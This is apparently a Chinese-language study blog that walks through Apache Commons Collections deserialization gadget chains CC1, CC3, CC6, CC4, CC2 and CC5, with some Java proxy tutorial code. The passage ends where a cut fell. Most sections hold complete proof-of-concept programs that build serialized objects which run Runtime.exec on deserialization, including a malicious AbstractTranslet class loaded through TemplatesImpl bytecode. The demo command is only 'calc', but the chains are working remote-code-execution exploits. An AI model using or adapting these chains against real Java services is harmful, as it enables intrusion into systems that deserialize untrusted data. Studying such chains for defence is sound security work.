Runtime 对象不能序列化，但是 Runtime.class 可以序列化，通过反射来调用

```java
Class c = Runtime.class;
Method getRuntimeMethod = c.getMethod("getRuntime" , null);
Runtime r = (Runtime) getRuntimeMethod.invoke(null,null);
Method execMethod = c.getMethod("exec", String.class);
execMethod.invoke(r,"calc");
```

然后再将其修改为 InvokerTransformer 版本

```java
Method getRuntimeMethod = (Method) new InvokerTransformer("getMethod", new Class[]{String.class,Class[].class }, new Object[]{"getRuntime" , null}).transform(Runtime.class);
Runtime r = (Runtime) new InvokerTransformer("invoke" , new Class[]{Object.class, Object[].class} , new Object[]{null, null}).transform(getRuntimeMethod);
new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"}).transform(r);
```

这里因为是重复调用，所以考虑 ChainedTransformer

![image-20240402005900939](./images/10.webp)

可以看到 ChainedTransformer 的构造函数中传递一个方法数组并且赋值给这个变量，然后在transform中进行递归调用那我们先定义一个 Transformer 数组，然后传入 ChainedTransformer

```
Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})
        };
```

### if判断

第一个if判断

```java
memberType != null
```

是让我们的map里面的key与成员方法相同

跟进 Override 发现 target 里面有个 value 方法，所以将 Override.class 修改为 target.class 并且将map的"key"修改为"value"

![image-20240402010756051](./images/11.webp)

![image-20240402010823727](./images/12.webp)

### AnnotationTypeMismatchExceptionProxy对象

我们走到这里的时候会发现，这里的value是 AnnotationTypeMismatchExceptionProxy 对象

![image-20240402010942132](./images/13.webp)

回忆一下前面 chainedTransformer

```java
chainedTransformer.transform(Runtime.class);
```

调用的是Runtime.class对象

这里引入另一个类： ConstantTransformer

![image-20240402011144425](./images/14.webp)

可以看到 ConstantTransformer.transform 不管传入什么都会返回固定的值

那么我们只要让这个 iConstant为Runtime.class 即可

### 最终POC

```java
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InstantiateTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.TransformedMap;

import java.io.*;
import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.lang.reflect.Method;
import java.util.HashMap;
import java.util.Map;

public class RunTest {
    public static void main(String[] args) throws Exception {
        //构造transformers调用链
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);

        //
        HashMap<Object,Object> hashMap = new HashMap<>();
        hashMap.put("value","aaa");
        Map<Object,Object> transformedMap = TransformedMap.decorate(hashMap,null,chainedTransformer);

        Class c = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor constructor = c.getDeclaredConstructor(Class.class,Map.class);
        constructor.setAccessible(true);
        Object o =constructor.newInstance(Target.class,transformedMap);

        serialize(o);
        unserialize("ser.bin");
    }

    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream objectOutputStream = new ObjectOutputStream(new FileOutputStream("./ser.bin"));
        objectOutputStream.writeObject(obj);
    }
    public static Object unserialize(String filename) throws IOException, ClassNotFoundException {
        ObjectInputStream objectInputStream = new ObjectInputStream(new FileInputStream(filename));
        Object object = objectInputStream.readObject();
        return object;
    }
}
```

### Java代理:

```java
ProxyTest.java
package daili;

import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;

public class ProxyTest {
    public static void main(String[] args){
        IUser user = new UserImpl();
//        user.show();
        //静态代理
//        IUser userproxy = new UserProxy(user);
//        userproxy.show();
        //动态代理
        //要代理的接口、要做的事情、Classloader类加载器
        InvocationHandler userinvocationHandler = new UserInvocationHandler(user);
        IUser userproxy = (IUser) Proxy.newProxyInstance(user.getClass().getClassLoader(),user.getClass().getInterfaces(),userinvocationHandler);
        userproxy.show();
    }
}
```

```java
UerImpl.java
package daili;

public class UserImpl implements IUser{
    public UserImpl(){

    }
    public void show(){
        System.out.println("展示");
    }
}
```

```java
IUser.java接口
package daili;

public interface IUser {
    void show();
}
```

#### 静态代理：4

```java
package daili;
//静态代理
public class UserProxy implements IUser{
    IUser user;
    public UserProxy(){

    }
    public UserProxy(IUser user){this.user = user; }
    public void show(){
        user.show();
        System.out.println("调用了show");
    }

}
```

#### 动态代理：

如果调用了动态代理类的任意方法，则会调用动态代理类中的invoke方法：

```java
UserInvocationHanderler.java

package daili;
//动态代理
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Method;

public class UserInvocationHandler implements InvocationHandler{
    IUser user;
    public UserInvocationHandler(){

    }
    public UserInvocationHandler(IUser user){
        this.user = user;
    }
    @Override
    public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {

        method.invoke(user,args);
        return null;
    }
}
```

```java
//UserInvokcation为代理类，我们要使用的是user，所以将user这个代理对象传入
InvocationHandler userinvocationHandler = new UserInvocationHandler(user);
//生成动态代理对象：
IUser userproxy = (IUser) Proxy.newProxyInstance(user.getClass().getClassLoader()/*类加载器*/,user.getClass().getInterfaces()/*要传入的接口*/,userinvocationHandler/*要做的事情：代理user对象*/);
userproxy.show();
```

#### 利用方式:

```java
目标：B.f
调用链：A[O] - > O.abc - > B.f
O为动态代理类：
O[B]invoke - > f
//invoke - > 在有函数调用时自动执行
//拼接两条链：任意->固定
```

在查找transform的使用时，出了TransformedMap，还有LazyMap，我们继续尝试使用LazyMap构造cc链

![image-20240403192236604](./images/15.webp)

![image-20240403192255625](./images/16.webp)

进入LazyMap

![image-20240403192502296](./images/17.webp)

发现是在get方法中调用的transform，且factory是可控的，因此我们查看构造方法，发现还是一样的调用decorate对其进行赋值就行，我们继续查看哪里调用了get方法，这里方法特别多，我们直接来到触发点，还是AnnotationInvocationHandler类，但这次是invoke方法

![image-20240403192806351](./images/18.webp)

发现参数依然是我们可控的，只是有if判断需要我们进行绕过，简单来说就是不能调用equals方法，且调用的不能是有参方法，而我们的readObject正好有无参方法，且类名是可控的，如下图

![image-20240403193035325](./images/19.webp)

### POC2

```java
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.LazyMap;

import java.io.*;
import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Proxy;
import java.util.HashMap;
import java.util.Map;

public class CC6 {
    public static void main(String[] args) throws ClassNotFoundException, NoSuchMethodException, InvocationTargetException, InstantiationException, IllegalAccessException, IOException {
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})

        };
        ChainedTransformer chainedTransformer=new ChainedTransformer(transformers);
        Map<Object,Object> map = new HashMap<>();
        Map<Object,Object> lazyMap = LazyMap.decorate(map,chainedTransformer);

        //创建InvocationHandler
        Class c = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor constructor = c.getDeclaredConstructor(Class.class, Map.class);
        constructor.setAccessible(true);
        InvocationHandler h = (InvocationHandler) constructor.newInstance(Override.class,lazyMap);

        //因为InvocationHandler接收的是mao，所以这里代理的类型也得是map，想调用h的invoke，就像下边这么写就行，具体的我还不是很懂
        Map mapProxy = (Map) Proxy.newProxyInstance(LazyMap.class.getClassLoader(),new Class[]{Map.class},h);

        //继续实例化一个InvocationHandler来接收map
        InvocationHandler o = (InvocationHandler) constructor.newInstance(Override.class,mapProxy);

        serialize(o);
        unserialize("ser.bin");
    }

    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream objectOutputStream = new ObjectOutputStream(new FileOutputStream("./ser.bin"));
        objectOutputStream.writeObject(obj);
    }
    public static Object unserialize(String filename) throws IOException, ClassNotFoundException {
        ObjectInputStream objectInputStream = new ObjectInputStream(new FileInputStream(filename));
        Object object = objectInputStream.readObject();
        return object;
    }
}
```

## CC3

![](./images/02.webp)

CC3其实就是用InvokerTransformer调用了tp链，由于在fj1.2.24的时候已经了解过了这条链子，下面我就简单说说，具体的可以去看fj1.2.24的博客

这条链子主要是通过加载字节码达到任意代码执行的效果，通过InvokerTransformer的任意方法调用，执行到TemplatesImpl的newTransformer方法进而加载恶意类执行恶意代码，下面是详细分析

### TemplatesImpl

我闷先来到漏洞触发点

![image-20240404194527541](./images/20.webp)

发现这里将_class[_transletIndex]进行了实例化，也就是可以进行任意代码的执行，由于不是public用法，所以我们继续向上找

![image-20240404194937317](./images/21.webp)

于是就找到了newTransformer这个方法，既然已经找到了可以调用的方法，我们就继续完善调用条件即可，回到getTransletInstance，我们首先需要将class赋值为我们的恶意类才能进行操作

![image-20240404195317785](./images/22.webp)

所以我们继续跟进defineTransletClasses方法

![image-20240404200502690](./images/23.webp)

这里需要注意三个地方，第一个是_bytecodes不能为空，再就是这里_class[i] = loader.defineClass(_bytecodes[i]);进行了类加载操作，还有一个没标，就是图中的_tfactory也得赋值，否则会报错，最下面那个就是要求恶意类的父类必须是ABSTRACT_TRANSLET，否则会报异常，具体如下

![image-20240404200814491](./images/24.webp)

也就是AbstractTranslet这个类

![image-20240404201054434](./images/25.webp)

由于我们传入的byte是二维数组，所以最终的_transletIndex就会是1，进而实例化我们的恶意类，最后只需要将CC1中chainedtransforms的调用换成TemplatesImpl的newTransformer即可

### POC1

```java
import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;

import java.io.IOException;

public class Calc extends AbstractTranslet {
    static {
        try {
            Runtime.getRuntime().exec("calc");
        } catch (IOException e) {
            throw new RuntimeException(e);
        }
    }

    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {

    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {

    }
}
```

```java
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.TransformedMap;

import javax.xml.transform.TransformerConfigurationException;
import java.io.*;
import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.HashMap;
import java.util.Map;

public class CC3 {
    public static void main(String[] args) throws NoSuchMethodException, NoSuchFieldException, IllegalAccessException, TransformerConfigurationException, IOException, ClassNotFoundException, InvocationTargetException, InstantiationException {
        TemplatesImpl templates = new TemplatesImpl();
        Class ct = templates.getClass();
        byte[] code = Files.readAllBytes(Paths.get("E://漏洞复现/cc/CC1/src/main/java/Calc.class"));
        byte[][] bytes = {code};
        Field ctDeclaredField = ct.getDeclaredField("_bytecodes");
        ctDeclaredField.setAccessible(true);
        ctDeclaredField.set(templates,bytes);
        Field nameField = ct.getDeclaredField("_name");
        nameField.setAccessible(true);
        nameField.set(templates,"Chu0");
        Field tfactory = ct.getDeclaredField("_tfactory");
        tfactory.setAccessible(true);

        tfactory.set(templates,new TransformerFactoryImpl());
        //templates.newTransformer();
        Transformer[] transformers = new Transformer[]{
            new ConstantTransformer(templates),
                new InvokerTransformer("newTransformer",null,null)
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);

        HashMap<Object, Object> hashMap = new HashMap<>();
        hashMap.put("value","123");
        Map transformedMap = TransformedMap.decorate(hashMap,null,chainedTransformer);

        Class c = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor constructor = c.getDeclaredConstructor(Class.class,Map.class);
        constructor.setAccessible(true);
        Object o = constructor.newInstance(Target.class,transformedMap);
        //serialize(o);
        unserialize("ser.bin");
    }

    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream objectOutputStream = new ObjectOutputStream(new FileOutputStream("./ser.bin"));
        objectOutputStream.writeObject(obj);
    }
    public static Object unserialize(String filename) throws IOException, ClassNotFoundException {
        ObjectInputStream objectInputStream = new ObjectInputStream(new FileInputStream(filename));
        Object object = objectInputStream.readObject();
        return object;
    }
}
```

### POC2

我们可以发现如果被禁用了InvokerTransformer的话，CC哪条链都无法执行，这样的话我们就考虑能否不使用他来构造链子，于是就想找到一个不使用InvokerTransformer里面反射调用的方法，找到一个可以直接调用Templateslmpl的newTransformer的类：

所以CC3链子的作者找到了这样的一个类`TrAXFliter`（不存在序列化接口），可以直接调用newTransformer的类：

通过chainedTransformer类中的transform方法，先传入TrAXFilter.class，然后在通过InstantiateTransformer（存在序列化接口）的transform方法，对上面类和类的构造方法进行调用并将`TemplatesImpl Templates = new TemplatesImpl();`传入，触发TrAXFliter构造方法中的Templates.newInstance()方法。

```java
Transformer[] Transformers = new Transformer[]{
                new ConstantTransformer(TrAXFilter.class),
                new InstantiateTransformer(new Class[]{Templates.class},new Object[]{Templates})

        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(Transformers);
//        chainedTransformer.transform(1);
```

![image-20240404210853512](./images/26.webp)

![image-20240404210915350](./images/27.webp)

```java
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TrAXFilter;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;

import org.apache.commons.collections.functors.InstantiateTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.TransformedMap;

import javax.xml.transform.Templates;
import javax.xml.transform.TransformerConfigurationException;
import java.io.*;
import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.HashMap;
import java.util.Map;

public class CC32 {
    public static void main(String[] args) throws Exception {
        TemplatesImpl templates = new TemplatesImpl();
        Class ct = templates.getClass();
        byte[] code = Files.readAllBytes(Paths.get("E://漏洞复现/cc/CC1/src/main/java/Calc.class"));
        byte[][] bytes = {code};
        Field ctDeclaredField = ct.getDeclaredField("_bytecodes");
        ctDeclaredField.setAccessible(true);
        ctDeclaredField.set(templates,bytes);
        Field nameField = ct.getDeclaredField("_name");
        nameField.setAccessible(true);
        nameField.set(templates,"Chu0");
        Field tfactory = ct.getDeclaredField("_tfactory");
        tfactory.setAccessible(true);
        tfactory.set(templates,new TransformerFactoryImpl());

        Transformer[] transformers = new Transformer[]{
            new ConstantTransformer(TrAXFilter.class),
                new InstantiateTransformer(new Class[]{Templates.class},new Object[]{templates})
        };

        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        HashMap<Object,Object> map = new HashMap<>();
        //只对invokerTransformer进行赋值，此时就会在checkSetValue处调用transform方法
        Map<Object,Object> transformedMap = TransformedMap.decorate(map,null,chainedTransformer);

        transformedMap.put("value","value");
        Class c = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor constructor = c.getDeclaredConstructor(Class.class,Map.class);
        constructor.setAccessible(true);
        Object o = constructor.newInstance(Target.class,transformedMap);
        serialize(o);
        unserialize("ser.bin");

    }

    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream objectOutputStream = new ObjectOutputStream(new FileOutputStream("./ser.bin"));
        objectOutputStream.writeObject(obj);
    }
    public static Object unserialize(String filename) throws IOException, ClassNotFoundException {
        ObjectInputStream objectInputStream = new ObjectInputStream(new FileInputStream(filename));
        Object object = objectInputStream.readObject();
        return object;
    }
}
```

## CC6

![](./images/02.webp)

简单来说是DNSURL链与CC1的结合，利用HashMap调用某类的hashcode方法，再利用hashcode调用CC1中LazyMap链的get方法，进而链接整条线路

### TiedMapEntry.hashCode

利用 TiedMapEntry.hashCode 去触发 LazyMap.get,我们进来看一下它的 hashCode

![image-20240403233215141](./images/28.webp)

跟进 getValue

![image-20240403233236830](./images/29.webp)

再看一下它的构造函数

![image-20240403233243699](./images/30.webp)

就是构造键值对，那么只需要让其map为 LazyMap 即可

![image-20240403233253181](./images/31.webp)

然后再看 HashMap.readObject

### HashMap.readObject

![image-20240403233327793](./images/32.webp)

![image-20240403233335386](./images/33.webp)

就是这里触发 hashCode ,只需要让其key为 TiedMapEntry 即可

![image-20240403233343813](./images/34.webp)

因为对于map的赋值必须要用put，所以这里是用put进行的赋值

### 问题解决

这里的put会有一个问题，在他执行的时候也会调用hash方法，进而将整条链子 触发一次

![image-20240404130005220](./images/35.webp)

而最关键的是在lazyMap部分

![image-20240404130041260](./images/36.webp)

在这里触发完链子之后，会执行map.put操作，将key放到map里面，而我们能够执行factory.transform的条件是map中的key不存在。如果我们在序列化的时候将map中的key赋值，将会导致其在反序列化的时候无法进入if判断，进而导致命令执行失败，所以我们就需要用特定的语句在序列化之前将map中的key去掉

```java
lazyMap.remove("aaa");
```

### POC1

这里先给出链子（我自己写的版本）

```java
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import java.io.*;
import java.lang.reflect.Field;
import java.net.MalformedURLException;
import java.net.URL;
import java.util.HashMap;
import java.util.Map;

public class CC6Test {
    public static void main(String[] args) throws IOException, ClassNotFoundException, NoSuchFieldException, IllegalAccessException {
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})

        };
        ChainedTransformer chainedTransformer=new ChainedTransformer(transformers);
        Map<Object,Object> map = new HashMap<>();

        Map<Object,Object> lazyMap = LazyMap.decorate(map,chainedTransformer);
        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazyMap,"aaa");
        //查看构造函数，传入的key和value
       HashMap<Object, Object> map1 = new HashMap<>();
        //map的固定语法，必须要put进去,这里的put会将链子连起来，触发命令执行
        map1.put(tiedMapEntry, "bbb");
        lazyMap.remove("aaa");
       serialize(map1);
        //unserialize("ser.bin");
    }

    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream objectOutputStream = new ObjectOutputStream(new FileOutputStream("./ser.bin"));
        objectOutputStream.writeObject(obj);
    }
    public static Object unserialize(String filename) throws IOException, ClassNotFoundException {
        ObjectInputStream objectInputStream = new ObjectInputStream(new FileInputStream(filename));
        Object object = objectInputStream.readObject();
        return object;
    }
}
```

### POC2

这里和我自己的poc的区别就是在开始的时候将触发计算器的调用链改成了没用的transfrom，在序列化之前再将其替换回来，实测应该是对链子整体的触发没有什么影响。

```java
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import java.io.*;
import java.lang.reflect.Field;
import java.net.MalformedURLException;
import java.net.URL;
import java.util.HashMap;
import java.util.Map;

public class CC6Test {
    public static void main(String[] args) throws IOException, ClassNotFoundException, NoSuchFieldException, IllegalAccessException {
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})

        };
        ChainedTransformer chainedTransformer=new ChainedTransformer(transformers);

        Map<Object,Object> map = new HashMap<>();
        Map<Object,Object> lazyMap = LazyMap.decorate(map,new ConstantTransformer(1));

        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazyMap,"aaa");

        //查看构造函数，传入的key和value
       HashMap<Object, Object> map1 = new HashMap<>();
        //map的固定语法，必须要put进去,这里的put会将链子连起来，触发命令执行
        map1.put(tiedMapEntry, "bbb");
        lazyMap.remove("aaa");

        Class c = LazyMap.class;
        Field factoryField = c.getDeclaredField("factory");
        factoryField.setAccessible(true);
        factoryField.set(lazyMap,chainedTransformer);

       serialize(map1);
        //unserialize("ser.bin");
    }

    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream objectOutputStream = new ObjectOutputStream(new FileOutputStream("./ser.bin"));
        objectOutputStream.writeObject(obj);
    }
    public static Object unserialize(String filename) throws IOException, ClassNotFoundException {
        ObjectInputStream objectInputStream = new ObjectInputStream(new FileInputStream(filename));
        Object object = objectInputStream.readObject();
        return object;
    }
}
```

## CC4

![](./images/02.webp)

### 分析

因为 CommonsCollections4 除4.0的其他版本去掉了 InvokerTransformer 的 Serializable 继承，导致无法序列化。

我们找了 TransformingComparator.compare 进行字节码加载

![image-20240404222002550](./images/37.webp)

查看哪里调用了 TransformingComparator.compare，发现在 PriorityQueue.readObject

![image-20240404222043231](./images/38.webp)

![image-20240404222046911](./images/39.webp)

![image-20240404222049809](./images/40.webp)

![image-20240404222057346](./images/41.webp)

开始构造

先看 TransformingComparator 的构造方法

![image-20240404222116015](./images/42.webp)

可以直接赋值，然后看 PriorityQueue 的构造方法

![image-20240404222132557](./images/43.webp)

也可以直接复制，那么构造

```java
TransformingComparator transformingComparator = new TransformingComparator<>(chainedTransformer);
PriorityQueue priorityQueue = new PriorityQueue<>(transformingComparator);
```

但是此时还执不了，调试看

![image-20240404222241737](./images/44.webp)

此时size为0， 进不去， 如果想要进入，size最少为2，尝试构造

```java
priorityQueue.add(1);
priorityQueue.add(2);
```

但是会报错（虽然能弹出计算器但是不是想要的）我们跟进put

![image-20240404222355885](./images/45.webp)

![image-20240404222359129](./images/46.webp)

![image-20240404222406533](./images/47.webp)

![image-20240404222410306](./images/48.webp)

可见在put的时候就调用了compare方法，但我们需要在 readObject 的时候才调用所以我们要在前面将一些东西赋值为别的，反序列化的时候再改回来

### poc

```java
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TrAXFilter;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.collections4.Transformer;
import org.apache.commons.collections4.comparators.TransformingComparator;
import org.apache.commons.collections4.functors.ChainedTransformer;
import org.apache.commons.collections4.functors.ConstantTransformer;
import org.apache.commons.collections4.functors.InstantiateTransformer;

import javax.xml.transform.Templates;
import java.io.*;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.Comparator;
import java.util.PriorityQueue;

public class CC4Test {
    public static void main(String[] args) throws Exception{
        TemplatesImpl templates = new TemplatesImpl();
        Class ct = templates.getClass();
        byte[] code = Files.readAllBytes(Paths.get("E://漏洞复现/cc/CC1/src/main/java/Calc.class"));
        byte[][] bytes = {code};
        Field ctDeclaredField = ct.getDeclaredField("_bytecodes");
        ctDeclaredField.setAccessible(true);
        ctDeclaredField.set(templates,bytes);
        Field nameField = ct.getDeclaredField("_name");
        nameField.setAccessible(true);
        nameField.set(templates,"Chu0");
        Field tfactory = ct.getDeclaredField("_tfactory");
        tfactory.setAccessible(true);
        tfactory.set(templates,new TransformerFactoryImpl());

        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(TrAXFilter.class),
                new InstantiateTransformer(new Class[]{Templates.class},new Object[]{templates})
        };

        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);

        TransformingComparator transformingComparator = new TransformingComparator<>(new ConstantTransformer<>(1));

        PriorityQueue priorityQueue = new PriorityQueue<>(transformingComparator);
        priorityQueue.add(1);
        priorityQueue.add(2);

        Class c = transformingComparator.getClass();
        Field transformer = c.getDeclaredField("transformer");
        transformer.setAccessible(true);
        transformer.set(transformingComparator,chainedTransformer);

        //serialize(priorityQueue);
        unserialize("ser.bin");

    }
    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream objectOutputStream = new ObjectOutputStream(new FileOutputStream("./ser.bin"));
        objectOutputStream.writeObject(obj);
    }
    public static Object unserialize(String filename) throws IOException, ClassNotFoundException {
        ObjectInputStream objectInputStream = new ObjectInputStream(new FileInputStream(filename));
        Object object = objectInputStream.readObject();
        return object;
    }

}
```

## CC2

![](./images/02.webp)

直接给POC了，和CC4差不多的

```java
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TrAXFilter;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.collections4.Transformer;
import org.apache.commons.collections4.comparators.TransformingComparator;
import org.apache.commons.collections4.functors.ChainedTransformer;
import org.apache.commons.collections4.functors.ConstantTransformer;
import org.apache.commons.collections4.functors.InstantiateTransformer;
import org.apache.commons.collections4.functors.InvokerTransformer;

import javax.xml.transform.Templates;
import java.io.*;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.PriorityQueue;

public class CC42 {
    public static void main(String[] args) throws Exception{
        TemplatesImpl templates = new TemplatesImpl();
        Class ct = templates.getClass();
        byte[] code = Files.readAllBytes(Paths.get("E://漏洞复现/cc/CC1/src/main/java/Calc.class"));
        byte[][] bytes = {code};
        Field ctDeclaredField = ct.getDeclaredField("_bytecodes");
        ctDeclaredField.setAccessible(true);
        ctDeclaredField.set(templates,bytes);
        Field nameField = ct.getDeclaredField("_name");
        nameField.setAccessible(true);
        nameField.set(templates,"Chu0");
        Field tfactory = ct.getDeclaredField("_tfactory");
        tfactory.setAccessible(true);
        tfactory.set(templates,new TransformerFactoryImpl());

        InvokerTransformer invokerTransformer  = new InvokerTransformer("newTransformer",new Class[]{},new Object[]{});

        TransformingComparator transformingComparator = new TransformingComparator<>(new ConstantTransformer<>(1));

        PriorityQueue priorityQueue = new PriorityQueue<>(transformingComparator);
        priorityQueue.add(templates);
        priorityQueue.add(templates);

        Class c = transformingComparator.getClass();
        Field transformer = c.getDeclaredField("transformer");
        transformer.setAccessible(true);
        transformer.set(transformingComparator,invokerTransformer);

        //serialize(priorityQueue);
        unserialize("ser.bin");

    }
    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream objectOutputStream = new ObjectOutputStream(new FileOutputStream("./ser.bin"));
        objectOutputStream.writeObject(obj);
    }
    public static Object unserialize(String filename) throws IOException, ClassNotFoundException {
        ObjectInputStream objectInputStream = new ObjectInputStream(new FileInputStream(filename));
        Object object = objectInputStream.readObject();
        return object;
    }
}
```

## CC5

![](./images/02.webp)

### BadAttributeValueExpException

![image-20240404232502897](./images/49.webp)

![image-20240404232507378](./images/50.webp)

注意在构造函数的时候会直接调用 toString方法 ，所以一开始需要赋值一个其他的，反序列化的时候再给 TiedMapEntry

### TiedMapEntry

![image-20240404232533227](./images/51.webp)

![image-20240404232537113](./images/52.webp)

![image-20240404232541987](./images/53.webp)

### POC

```java
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import javax.management.BadAttributeValueExpException;
import java.io.*;
import java.lang.annotation.Target;
import java.lang.reflect.*;
import java.util.HashMap;
import java.util.Map;

public class CC5 {
    public static void main(String[] args) throws ClassNotFoundException, NoSuchMethodException, InvocationTargetException, InstantiationException, IllegalAccessException, IOException, NoSuchFieldException {
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})

        };
        ChainedTransformer chainedTransformer=new ChainedTransformer(transformers);
        Map<Object,Object> map = new HashMap<>();
        Map<Object,Object> lazyMap = LazyMap.decorate(map,chainedTransformer);

        //创建InvocationHandler
        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazyMap, "123");

        BadAttributeValueExpException badAttributeValueExpException = new BadAttributeValueExpException(new ConstantTransformer(1));

        Class c = BadAttributeValueExpException.class;
        Field val = c.getDeclaredField("val");
        val.setAccessible(true);
        val.set(badAttributeValueExpException,tiedMapEntry);

        //serialize(badAttributeValueExpException);
        unserialize("ser.bin");
    }

    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream objectOutputStream = new ObjectOutputStream(new FileOutputStream("./ser.bin"));
